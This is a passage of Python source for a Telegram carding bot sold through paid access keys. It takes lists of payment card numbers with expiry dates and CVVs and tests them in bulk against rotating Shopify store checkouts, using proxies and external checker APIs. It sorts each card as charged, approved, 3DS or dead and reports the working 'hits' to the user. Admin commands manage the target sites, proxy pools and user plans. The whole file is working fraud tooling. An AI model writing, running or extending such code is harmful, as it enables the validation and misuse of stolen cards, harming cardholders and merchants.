        if st == "invalid": bot.reply_to(m, panel("❌ Iɴᴠᴀʟɪᴅ", f"<code>{key}</code> ɴᴏᴛ ꜰᴏᴜɴᴅ")); return
        if st == "already": bot.reply_to(m, panel("❌ Aʟʀᴇᴀᴅʏ", "Yᴏᴜ ᴀʟʀᴇᴀᴅʏ ʀᴇᴅᴇᴇᴍᴇᴅ")); return
        if st == "used":    bot.reply_to(m, panel("❌ Uꜱᴇᴅ", "Tʜɪꜱ ᴋᴇʏ ɪꜱ ᴜꜱᴇᴅ")); return
        if st == "error":   bot.reply_to(m, panel("❌ Eʀʀᴏʀ", "Try again")); return
        db_set_plan(uid, row["plan"], row["days"])
        bot.reply_to(m, panel("✅ Rᴇᴅᴇᴇᴍᴇᴅ",
            f"◈ Pʟᴀɴ ▸ {row['plan']}\n◈ Dᴀʏꜱ ▸ {row['days']}"))
    except Exception as e: log.warning(f"redeem: {e}")

@bot.message_handler(commands=["mykey"])
def cmd_mykey(m):
    try:
        uid = m.from_user.id
        db_upsert_user(uid, m.from_user.username)
        with dbc() as c:
            rows = c.execute("""SELECT k.key, k.plan, k.days FROM key_redeems r
                                JOIN keys k ON k.key=r.key WHERE r.uid=?""", (uid,)).fetchall()
        if not rows: bot.reply_to(m, panel("🔑 Kᴇʏꜱ", "None ʀᴇᴅᴇᴇᴍᴇᴅ ʏᴇᴛ")); return
        L = [f"<code>{r['key']}</code> ▸ {r['plan']} {r['days']}d" for r in rows]
        bot.reply_to(m, panel(f"🔑 Mʏ Kᴇʏꜱ ({len(rows)})", "\n".join(L)))
    except Exception as e: log.warning(f"mykey: {e}")

# ── /chk ─────────────────────────────────────────────────────────────────────
@bot.message_handler(commands=["chk"])
def cmd_chk(m):
    try:
        if not guard_premium(m): return
        uid = m.from_user.id
        p = m.text.strip().split(maxsplit=1)
        if len(p) > 1:
            c = parse_card(p[1])
            if c:
                _user_state[uid] = {"cards":[c]}
                bot.reply_to(m, panel("🛒 Sɪᴛᴇ", "Cʜᴏᴏꜱᴇ ꜱɪᴛᴇ:"), reply_markup=kb_site()); return
        if m.reply_to_message:
            rm = m.reply_to_message
            if rm.document:
                w = bot.reply_to(m, "⏳ Rᴇᴀᴅɪɴɢ…")
                fi = bot.get_file(rm.document.file_id)
                raw = bot.download_file(fi.file_path).decode("utf-8", errors="ignore")
                cards = parse_cards(raw)
                if not cards:
                    bot.edit_message_text("❌ Nᴏ ᴄᴀʀᴅꜱ.", m.chat.id, w.message_id); return
                if len(cards) > BULK_CHUNK:
                    excess = len(cards) - BULK_CHUNK
                    over = cards[BULK_CHUNK:]; cards = cards[:BULK_CHUNK]
                    bot.send_document(m.chat.id,
                        io.BytesIO("\n".join(over).encode()),
                        visible_file_name=f"remaining_{excess}.txt",
                        caption=panel("📦 Rᴇᴍᴀɪɴɪɴɢ", f"{excess} ᴄᴀʀᴅꜱ ʙᴀᴄᴋ"))
                _user_state[uid] = {"cards":cards}
                bot.edit_message_text(panel("🛒 Sɪᴛᴇ", f"{len(cards)} ᴄᴀʀᴅꜱ. Cʜᴏᴏꜱᴇ:"),
                    m.chat.id, w.message_id, reply_markup=kb_site()); return
            elif rm.text:
                cards = parse_cards(rm.text)
                if cards:
                    _user_state[uid] = {"cards":cards}
                    bot.reply_to(m, panel("🛒 Sɪᴛᴇ", f"{len(cards)} ᴄᴀʀᴅꜱ. Cʜᴏᴏꜱᴇ:"),
                                 reply_markup=kb_site()); return
        bot.reply_to(m, panel("📌 Uꜱᴀɢᴇ", "/chk cc|mm|yy|cvv\n/chk (reply .txt)"))
    except Exception as e: log.warning(f"chk: {e}")

# ── /bin ─────────────────────────────────────────────────────────────────────
@bot.message_handler(commands=["bin"])
def cmd_bin(m):
    try:
        db_upsert_user(m.from_user.id, m.from_user.username)
        p = m.text.strip().split(maxsplit=1)
        raw = p[1] if len(p) > 1 else ""
        if not raw and m.reply_to_message and m.reply_to_message.text:
            raw = m.reply_to_message.text.strip().splitlines()[0]
        b6 = _extract_b6(raw)
        if not b6:
            bot.reply_to(m, panel("📌", "/bin 123456\n/bin 4571730000000000")); return
        w = bot.reply_to(m, "⏳ Lᴏᴏᴋɪɴɢ…")
        info = asyncio.run(_lookup_bin(b6))
        bot.edit_message_text(panel("🔎 Bɪɴ", f"<code>{b6}</code>\n{info}"),
                              m.chat.id, w.message_id)
    except Exception as e: log.warning(f"bin: {e}")

# ── admin commands ───────────────────────────────────────────────────────────
@bot.message_handler(commands=["genkey"])
def cmd_genkey(m):
    if not guard_admin(m): return
    p = m.text.strip().split()
    if len(p) < 4: bot.reply_to(m, "/genkey plan days max_users [qty]"); return
    try:
        plan, days, mx = p[1], int(p[2]), int(p[3])
        qty = int(p[4]) if len(p) > 4 else 1
        keys = []
        for _ in range(qty):
            slug = "MULTI" if mx > 1 else "SOLO"
            k = f"{slug}-{''.join(random.choices(string.ascii_uppercase+string.digits, k=6))}-{days}D-{mx}U"
            db_save_key(k, plan, days, mx, m.from_user.id); keys.append(k)
        bot.reply_to(m, panel("🔑 Kᴇʏꜱ", "\n".join(f"<code>{k}</code>" for k in keys)))
    except Exception as e: log.warning(f"genkey: {e}")

@bot.message_handler(commands=["addsite"])
def cmd_addsite(m):
    if not guard_admin(m): return
    try:
        text = ""
        if m.reply_to_message:
            rm = m.reply_to_message
            if rm.document:
                fi = bot.get_file(rm.document.file_id)
                text = bot.download_file(fi.file_path).decode("utf-8", errors="ignore")
            elif rm.text: text = rm.text
        if not text and len(m.text.split()) > 1:
            text = " ".join(m.text.split()[1:]).replace(",", "\n")
        added = 0
        for line in text.splitlines():
            u = line.strip().rstrip("/")
            if not u: continue
            if not u.startswith("http"): u = "https://" + u
            if _append_line(F_SITES, u): added += 1
        _refresh_site()
        bot.reply_to(m, panel("✅ Sɪᴛᴇꜱ", f"Aᴅᴅᴇᴅ {added} · Tᴏᴛᴀʟ {len(_read_lines(F_SITES))}"))
    except Exception as e: log.warning(f"addsite: {e}")

@bot.message_handler(commands=["addapi"])
def cmd_addapi(m):
    if not guard_admin(m): return
    try:
        text = m.reply_to_message.text if m.reply_to_message and m.reply_to_message.text else \
               (" ".join(m.text.split()[1:]) if len(m.text.split()) > 1 else "")
        added = 0
        for line in text.splitlines():
            u = line.strip()
            if not u: continue
            if not u.startswith("http"): u = "https://" + u
            if _append_line(F_APIS, u):
                _api_alive[u] = True
                _api_fails[u] = 0
                _api_parked_at[u] = 0
                added += 1
        _refresh_api()
        bot.reply_to(m, panel("✅ Aᴘɪꜱ", f"Aᴅᴅᴇᴅ {added} · Tᴏᴛᴀʟ {len(_read_lines(F_APIS))}"))
    except Exception as e: log.warning(f"addapi: {e}")

@bot.message_handler(commands=["delapi"])
def cmd_delapi(m):
    if not guard_admin(m): return
    p = m.text.strip().split(maxsplit=1)
    if len(p) < 2: bot.reply_to(m, "/delapi <url>\n/delapi parked"); return
    arg = p[1].strip()
    if arg.lower() == "parked":
        with _flocks[F_APIS]:
            ex = [u for u in _read_lines(F_APIS) if _api_alive.get(u, True)]
            _write_lines(F_APIS, ex)
        _refresh_api()
        bot.reply_to(m, panel("🗑 Pᴜʀɢᴇᴅ", f"{len(ex)} ʀᴇᴍᴀɪɴ")); return
    ok = _remove_line(F_APIS, arg); _refresh_api()
    bot.reply_to(m, panel("🗑 Dᴇʟᴇᴛᴇᴅ" if ok else "❌ Nᴏᴛ Fᴏᴜɴᴅ", arg))

@bot.message_handler(commands=["addpxy"])
def cmd_addpxy(m):
    if not guard_admin(m): return
    try:
        text = ""
        if m.reply_to_message:
            rm = m.reply_to_message
            if rm.document:
                fi = bot.get_file(rm.document.file_id)
                text = bot.download_file(fi.file_path).decode("utf-8", errors="ignore")
            elif rm.text: text = rm.text
        if not text and len(m.text.split()) > 1:
            text = " ".join(m.text.split()[1:]).replace(",", "\n")
        added = 0
        for line in text.splitlines():
            p = normalise_proxy(line)
            if p and _append_line(F_PROXY, p): added += 1
        bot.reply_to(m, panel("✅ Pʀᴏxɪᴇꜱ", f"Aᴅᴅᴇᴅ {added} · Tᴏᴛᴀʟ {len(_read_lines(F_PROXY))}"))
    except Exception as e: log.warning(f"addpxy: {e}")

@bot.message_handler(commands=["adduser"])
def cmd_adduser(m):
    if not guard_admin(m): return
    p = m.text.strip().split()
    if len(p) < 4: bot.reply_to(m, "/adduser uid plan days"); return
    try:
        target, plan, days = int(p[1]), p[2], int(p[3])
        db_upsert_user(target, ""); db_set_plan(target, plan, days)
        bot.reply_to(m, panel("✅", f"UID {target} · {plan} · {days}d"))
    except Exception as e: log.warning(f"adduser: {e}")

@bot.message_handler(commands=["ban"])
def cmd_ban(m):
    if not guard_admin(m): return
    p = m.text.strip().split()
    if len(p) < 2: bot.reply_to(m, "/ban uid"); return
    try:
        target = int(p[1])
        with _dbl, dbc() as c:
            c.execute("UPDATE users SET plan='banned',expires=0 WHERE uid=?", (target,))
        bot.reply_to(m, panel("🔨 Bᴀɴɴᴇᴅ", str(target)))
    except Exception as e: log.warning(f"ban: {e}")

@bot.message_handler(commands=["broadcast"])
def cmd_broadcast(m):
    if not guard_admin(m): return
    try:
        src = m.reply_to_message
        if not src or not (src.text or src.caption):
            bot.reply_to(m, panel("📢", "Rᴇᴘʟʏ ᴛᴏ ᴀ ᴍᴇꜱꜱᴀɢᴇ")); return
        raw = src.text or src.caption
        styled = to_styled(raw)
        body = f"<b>{styled}</b>"
        chunks = [body[i:i+4000] for i in range(0, len(body), 4000)] or [body]
        ok = fail = 0
        for uid in db_all_uids():
            try:
                for ch in chunks:
                    bot.send_message(uid, ch, parse_mode="HTML"); time.sleep(0.03)
                ok += 1
            except Exception: fail += 1
        bot.reply_to(m, panel("📢 Bʀᴏᴀᴅᴄᴀꜱᴛ",
            f"Sᴇɴᴛ {ok} · Fᴀɪʟᴇᴅ {fail}"))
    except Exception as e: log.warning(f"broadcast: {e}")

@bot.message_handler(commands=["stats","status"])
def cmd_stats(m):
    try:
        db_upsert_user(m.from_user.id, m.from_user.username)
        tu, tp, tk = db_stats()
        apis_alive = sum(1 for u in _read_lines(F_APIS) if _api_alive.get(u, True))
        apis_park  = len(_read_lines(F_APIS)) - apis_alive
        body = (f"◈ Uꜱᴇʀꜱ    ▸ {tu} (💎 {tp})\n"
                f"◈ Sɪᴛᴇꜱ    ▸ {len(_read_lines(F_SITES))}\n"
                f"◈ Pʀᴏxɪᴇꜱ  ▸ {len(_read_lines(F_PROXY))}\n"
                f"◈ Aᴘɪꜱ     ▸ {apis_alive} ᴀʟɪᴠᴇ · {apis_park} ᴘᴀʀᴋᴇᴅ\n"
                f"◈ Kᴇʏꜱ     ▸ {tk}\n{D2}\n⏱ {ist_now()}")
        bot.reply_to(m, panel("📊 Sᴛᴀᴛꜱ", body, f"🤖 {BOT_NAME}"))
    except Exception as e: log.warning(f"stats: {e}")

# ── FSM custom site ──────────────────────────────────────────────────────────
@bot.message_handler(content_types=["text"],
                     func=lambda m: _user_state.get(m.from_user.id, {}).get("awaiting_site"))
def fsm_site(m):
    try:
        uid = m.from_user.id
        if uid not in _user_state or not _user_state[uid].get("awaiting_site"): return
        url = (m.text or "").strip().rstrip("/")
        if not url.startswith("http"): url = "https://" + url
        _user_state[uid]["site"] = url
        _user_state[uid]["awaiting_site"] = False
        log.info(f"[fsm] {uid} site={url}")
        bot.send_message(m.chat.id,
            panel("🌐 Pʀᴏxʏ", f"Sɪᴛᴇ ▸ <code>{url}</code>\nUsᴇ ᴘʀᴏxʏ?"),
            reply_markup=kb_proxy())
    except Exception as e: log.warning(f"fsm_site: {e}")

# ── callback ─────────────────────────────────────────────────────────────────
@bot.callback_query_handler(func=lambda c: True)
def handle_cb(call):
    try:
        uid   = call.from_user.id
        uname = call.from_user.username or str(uid)
        data  = call.data
        cid   = call.message.chat.id
        mid   = call.message.message_id
        db_upsert_user(uid, uname)

        def edit(t, mk=None):
            try: bot.edit_message_text(t, cid, mid, reply_markup=mk, parse_mode="HTML")
            except Exception as e: log.debug(f"edit cb: {e}")
        def ans(t="", alert=False):
            try: bot.answer_callback_query(call.id, t, show_alert=alert)
            except Exception: pass

        if data == "noop": ans(); return

        if data.startswith("stop_"):
            target = int(data.split("_")[1])
            if uid != target and uid not in ADMIN_IDS: ans("🚫", True); return
            ev = _bulk_stop.get(target)
            if ev and _bulk_active.get(target):
                ev.set(); ans("⛔ Sᴛᴏᴘᴘɪɴɢ…"); log.info(f"[stop] {target}")
            else: ans("Nᴏ ᴀᴄᴛɪᴠᴇ ᴄʜᴇᴄᴋ", True)
            return

        if data == "menu_main":
            body = f"◈ Uꜱᴇʀ ▸ @{uname}\n◈ Pʟᴀɴ ▸ {db_plan_label(uid)}"
            edit(panel(f"⚡ {BOT_NAME}", body, "Sᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ"), kb_main(uid))

        elif data == "menu_checker":
            if not db_is_premium(uid): ans("🔒 Pʀᴇᴍɪᴜᴍ", True); return
            edit(panel("🔍 Cʜᴇᴄᴋᴇʀ", "/chk cc|mm|yy|cvv\n/chk (reply .txt)\n/bulk chunk 10k"), kb_checker())

        elif data == "menu_buy":
            edit(panel("💎 Pʟᴀɴꜱ", "$7 → 7ᴅ\n$15 → 1M\n$35 → 3M\n\nCᴏɴᴛᴀᴄᴛ " + OWNER_TG,
                f"🤖 {BOT_NAME}"),
                types.InlineKeyboardMarkup([
                    [Btn("💎 Bᴜʏ", style="success", url=f"https://t.me/{OWNER_TG.lstrip('@')}")],
                    [Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data="menu_main")]
                ]))

        elif data == "menu_tools":
            edit(panel("🛠️ Tᴏᴏʟꜱ", "/bin 123456 — Bɪɴ\n/mykey — Mʏ Kᴇʏꜱ\n/stats — Bᴏᴛ Sᴛᴀᴛꜱ"),
                 kb_back())

        elif data == "menu_stats":
            tu, tp, tk = db_stats()
            a_a = sum(1 for u in _read_lines(F_APIS) if _api_alive.get(u, True))
            body = (f"Uꜱᴇʀꜱ {tu} (💎{tp})\nSɪᴛᴇꜱ {len(_read_lines(F_SITES))}\n"
                    f"Pʀᴏxɪᴇꜱ {len(_read_lines(F_PROXY))}\nAᴘɪꜱ {a_a}/{len(_read_lines(F_APIS))}\nKᴇʏꜱ {tk}")
            edit(panel("📊 Sᴛᴀᴛꜱ", body), kb_back())

        elif data == "gate_shopify":
            if not db_is_premium(uid): ans("🔒", True); return
            st = _user_state.get(uid, {})
            if not st.get("cards"): ans("Nᴏ ᴄᴀʀᴅꜱ", True); return
            edit(panel("🛒 Sɪᴛᴇ", "Cʜᴏᴏꜱᴇ:"), kb_site())

        elif data == "site_bot":
            site = _next_site()
            if not site: ans("Nᴏ ꜱɪᴛᴇꜱ", True); return
            _user_state.setdefault(uid, {})["site"] = site
            edit(panel("🌐 Pʀᴏxʏ", f"Sɪᴛᴇ: {site.replace('https://','')}\nUsᴇ ᴘʀᴏxʏ?"), kb_proxy())

        elif data == "site_custom":
            _user_state.setdefault(uid, {})["awaiting_site"] = True
            edit(panel("🔗 Cᴜꜱᴛᴏᴍ Sɪᴛᴇ", "Sᴇɴᴅ ᴜʀʟ:"))

        elif data == "site_mode_back":
            edit(panel("🔍 Cʜᴇᴄᴋᴇʀ", "Cʜᴏᴏꜱᴇ:"), kb_checker())

        elif data in ("pxy_yes", "pxy_no"):
            st = _user_state.get(uid, {})
            cards = st.get("cards", [])
            site  = st.get("site", "")
            if not cards: ans("Sᴇꜱꜱɪᴏɴ ᴇxᴘɪʀᴇᴅ. /chk", True); return
            if _bulk_active.get(uid): ans("Rᴜɴɴɪɴɢ", True); return
            proxy = random.choice(_read_lines(F_PROXY)) if (data == "pxy_yes" and _read_lines(F_PROXY)) else ""
            edit(panel("⏳ Sᴛᴀʀᴛɪɴɢ…",
                f"Cᴀʀᴅꜱ {len(cards)}\nPʀᴏxʏ {'✅' if proxy else '🚫'}"), kb_stop(uid))
            ans()

            log.info(f"[worker] spawn uid={uid} cards={len(cards)} site={site} proxy={'yes' if proxy else 'no'}")
            threading.Thread(
                target=_run_worker_thread,
                args=(cid, mid, uid, uname, cards, site, proxy),
                daemon=True,
                name=f"worker-{uid}",
            ).start()

        elif data == "adm_panel":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            tu, tp, tk = db_stats()
            body = f"Uꜱᴇʀꜱ {tu}\nSɪᴛᴇꜱ {len(_read_lines(F_SITES))}\nPʀᴏxɪᴇꜱ {len(_read_lines(F_PROXY))}"
            edit(panel("👑 Aᴅᴍɪɴ", body), kb_admin())

        elif data == "adm_users":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            rows = db_all_users()
            L = [f"<code>{r['uid']}</code> @{r['username'] or '?'} [{r['plan']}]" for r in rows]
            edit(panel(f"👥 Uꜱᴇʀꜱ ({len(rows)})", "\n".join(L) or "none"), kb_back("adm_panel"))

        elif data == "adm_sites":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            s = _read_lines(F_SITES)
            L = [f"<code>{x.replace('https://','')}</code>" for x in s[:20]]
            edit(panel(f"🔗 Sɪᴛᴇꜱ ({len(s)})", "\n".join(L) or "none"), kb_back("adm_panel"))

        elif data == "adm_apis":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            urls = _read_lines(F_APIS)
            a = [u for u in urls if _api_alive.get(u, True)]
            p = [u for u in urls if not _api_alive.get(u, True)]
            L = [f"✅ {u.replace('https://','')}" for u in a[:10]]
            if p: L.append(D2); L += [f"❌ {u.replace('https://','')}" for u in p[:6]]
            edit(panel(f"📡 Aᴘɪꜱ ({len(a)}/{len(urls)})", "\n".join(L) or "none"), kb_back("adm_panel"))

        elif data == "adm_proxies":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            p = _read_lines(F_PROXY)
            L = [f"<code>{x}</code>" for x in p[:20]]
            edit(panel(f"🌐 Pʀᴏxɪᴇꜱ ({len(p)})", "\n".join(L) or "none"), kb_back("adm_panel"))

        elif data == "adm_bc":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            edit(panel("📢 Bʀᴏᴀᴅᴄᴀꜱᴛ", "Rᴇᴘʟʏ ᴛᴏ ᴍꜱɢ ᴡɪᴛʜ /broadcast"), kb_back("adm_panel"))

        elif data == "adm_sweep":
            if uid not in ADMIN_IDS: ans("🚫", True); return
            ans("🔄")
            threading.Thread(target=lambda: asyncio.run(_sweep()), daemon=True).start()

        ans()
    except Exception as e:
        log.warning(f"cb: {e}")

# ── worker thread wrapper ────────────────────────────────────────────────────
def _run_worker_thread(cid, mid, uid, uname, cards, site, proxy):
    loop = None
    try:
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        loop.run_until_complete(_worker(cid, mid, uid, uname, cards, site, proxy))
    except Exception as e:
        log.error(f"[worker] crash uid={uid}: {e}", exc_info=True)
    finally:
        try:
            if loop: loop.close()
        except Exception: pass
        _bulk_active[uid] = False
        _bulk_stop.pop(uid, None)
        _edit_lock.pop(uid, None)
        log.info(f"[worker] exit uid={uid}")

# ── worker ───────────────────────────────────────────────────────────────────
def _throttle_ok(uid, force=False):
    now = time.time()
    last = _edit_lock.get(uid, 0)
    if force or (now - last) >= EDIT_THROTTLE:
        _edit_lock[uid] = now
        return True
    return False

async def _worker(cid, mid, uid, uname, cards, site, proxy):
    total = len(cards)
    _bulk_active[uid] = True
    _bulk_stop[uid]   = threading.Event()
    stop = _bulk_stop[uid]
    db_session_init(uid, cid, mid)
    log.info(f"[worker] start uid={uid} total={total}")

    charged, approved, threeds, dead, errors = [], [], [], [], []
    last_cc = last_resp = "—"
    last_site = site or "—"
    last_price = None; last_curr = ""
    sem = asyncio.Semaphore(MAX_THREADS)
    done_ctr = 0

    async def _one(card, idx):
        nonlocal last_cc, last_resp, last_site, last_price, last_curr, done_ctr
        if stop.is_set(): return
        kind = "error"; resp = "?"; res = {}; card_site = site or "—"
        try:
            for attempt in range(ERROR_RETRY_COUNT):
                if stop.is_set(): return
                async with sem:
                    if stop.is_set(): return
                    card_site = _next_site() or site
                    res = await call_shopify(card, card_site, proxy, stop)
                    kind = classify(res)
                    resp = res.get("Response", "?")
                if kind != "error": break
                if attempt < ERROR_RETRY_COUNT - 1:
                    await asyncio.sleep(ERROR_RETRY_DELAY)
        except Exception as e:
            log.warning(f"[check] uid={uid} card_err={e}")

        if stop.is_set(): return
        num = card.split("|")[0]
        binf = await _lookup_bin(num[:6]) if kind in ("charged","approved","threeds") else ""
        last_cc = card; last_resp = resp; last_site = card_site
        last_price = res.get("Price"); last_curr = res.get("Currency","")

        pt = _fmt_price(last_price, last_curr)
        tail = f"{pt} | {binf}".strip(" |") if binf else pt

        if kind == "charged":
            db_session_tick(uid, "charged"); charged.append(f"{card} | {card_site} | {resp} | {tail}")
        elif kind == "approved":
            db_session_tick(uid, "approved"); approved.append(f"{card} | {card_site} | {resp} | {tail}")
        elif kind == "threeds":
            db_session_tick(uid, "threeds"); threeds.append(f"{card} | {resp}")
        elif kind == "error":
            db_session_tick(uid, "errors"); errors.append(f"{card} | {resp} (3x retry)")
        else:
            db_session_tick(uid, "dead"); dead.append(f"{card} | {resp}")

        done_ctr += 1
        log.info(f"[check] uid={uid} {done_ctr}/{total} {kind.upper()} {card[:6]}*** resp={resp}")

        s = db_session_get(uid)
        force = kind in ("charged","approved","threeds")
        if s and _throttle_ok(uid, force):
            try:
                bot.edit_message_text(
                    build_dashboard(uname, uid, total, done_ctr, s, last_cc, last_resp,
                                    last_site, last_price, last_curr),
                    cid, mid, reply_markup=kb_stop(uid), parse_mode="HTML")
            except Exception as e:
                log.debug(f"[edit] uid={uid}: {e}")

        if kind in ("charged","approved"):
            try: bot.send_message(cid, build_hit(uname, uid, card, res, kind, binf),
                                  parse_mode="HTML")
            except Exception as e:
                log.debug(f"[hit] uid={uid}: {e}")

    tasks = [asyncio.create_task(_one(c, i)) for i, c in enumerate(cards)]
    await asyncio.gather(*tasks, return_exceptions=True)

    _bulk_active[uid] = False
    db_session_close(uid)
    s = db_session_get(uid)
    checked = s["checked"] if s else 0
    try:
        bot.edit_message_text(
            build_dashboard(uname, uid, total, checked, s, last_cc, last_resp,
                            last_site, last_price, last_curr),
            cid, mid, reply_markup=kb_done(), parse_mode="HTML")
    except Exception as e:
        log.debug(f"[final edit] uid={uid}: {e}")

    if checked > 1:
        txt = build_results(uname, uid, total, s["start_ts"] if s else int(time.time()),
                            charged, approved, threeds, dead, errors)
        if stop.is_set():
            txt = f"--- STOPPED ({checked}/{total}) ---\n\n" + txt
        try:
            bot.send_document(cid, io.BytesIO(txt.encode()),
                visible_file_name=f"results_{datetime.now(IST).strftime('%Y%m%d_%H%M%S')}.txt",
                caption=panel("📄 Rᴇꜱᴜʟᴛꜱ",
                    f"Tᴏᴛᴀʟ {total}\nCʜᴀʀɢᴇᴅ {len(charged)}\nAᴘᴘʀᴏᴠᴇᴅ {len(approved)}\n"
                    f"3Dꜱ {len(threeds)}\nDᴇᴀᴅ {len(dead)}\nEʀʀᴏʀꜱ {len(errors)}"),
                parse_mode="HTML")
        except Exception as e:
            log.warning(f"[send doc] uid={uid}: {e}")
    log.info(f"[worker] finish uid={uid} checked={checked}/{total} "
             f"chg={len(charged)} app={len(approved)} 3ds={len(threeds)} "
             f"dead={len(dead)} err={len(errors)}")

# ── health + sweep ───────────────────────────────────────────────────────────
async def _health_all():
    try:
        urls = _read_lines(F_APIS)
        if not urls: return
        sem = asyncio.Semaphore(20)
        async def _probe(u):
            async with sem:
                for path in ("/health", "/shopii/health", "/"):
                    try:
                        async with aiohttp.ClientSession(
                            timeout=aiohttp.ClientTimeout(total=10)) as s:
                            async with s.get(u.rstrip("/") + path) as r:
                                if r.status < 500:
                                    return True
                    except Exception:
                        continue
                return False
        results = await asyncio.gather(*[_probe(u) for u in urls],
                                       return_exceptions=True)
        revived = parked = 0
        for u, ok in zip(urls, results):
            if not isinstance(ok, bool): continue
            prev = _api_alive.get(u, True)
            if ok:
                _api_alive[u] = True
                _api_fails[u] = 0
                if not prev: revived += 1
            else:
                if _api_alive.get(u, True):
                    _api_alive[u] = False
                    _api_parked_at[u] = time.time()
                parked += 1
        _refresh_api()
        log.info(f"[health] alive={sum(1 for v in _api_alive.values() if v)} "
                 f"parked={parked} revived={revived}")
    except Exception as e:
        log.warning(f"health: {e}")

async def _sweep():
    try:
        px = _read_lines(F_PROXY)
        if not px: return
        sem = asyncio.Semaphore(15)
        async def _one(p):
            async with sem: return p, await _probe_proxy(p)
        results = await asyncio.gather(*[_one(p) for p in px], return_exceptions=True)
        alive = []; dead = 0
        for r in results:
            if isinstance(r, tuple):
                p, ok = r
                if ok: alive.append(p)
                else:  dead += 1
        with _flocks[F_PROXY]: _write_lines(F_PROXY, alive)
        log.info(f"[sweep] alive={len(alive)} dead={dead}")
        for aid in ADMIN_IDS:
            try: bot.send_message(aid, panel("🔄 Sᴡᴇᴇᴘ",
                f"Aʟɪᴠᴇ {len(alive)} · Dᴇᴀᴅ {dead}"), parse_mode="HTML")
            except Exception: pass
    except Exception as e: log.warning(f"sweep: {e}")

def _bg_loop():
    while True:
        time.sleep(PROXY_SWEEP_SECS)
        try: asyncio.run(_sweep())
        except Exception as e: log.warning(f"bg sweep: {e}")

def _health_loop():
    while True:
        time.sleep(HEALTH_INTERVAL)
        try: asyncio.run(_health_all())
        except Exception as e: log.warning(f"bg health: {e}")

# ── main ─────────────────────────────────────────────────────────────────────
if __name__ == "__main__":
    log.info(f"{BOT_NAME} — sites={len(_read_lines(F_SITES))} "
             f"apis={len(_read_lines(F_APIS))} proxies={len(_read_lines(F_PROXY))}")
    threading.Thread(target=_bg_loop, daemon=True, name="sweep-loop").start()
    threading.Thread(target=_health_loop, daemon=True, name="health-loop").start()
    try: asyncio.run(_health_all())
    except Exception: pass

    log.info("[main] entering infinity_polling")
    bot.infinity_polling(allowed_updates=telebot.util.update_types,
                         skip_pending=True, timeout=60, long_polling_timeout=60)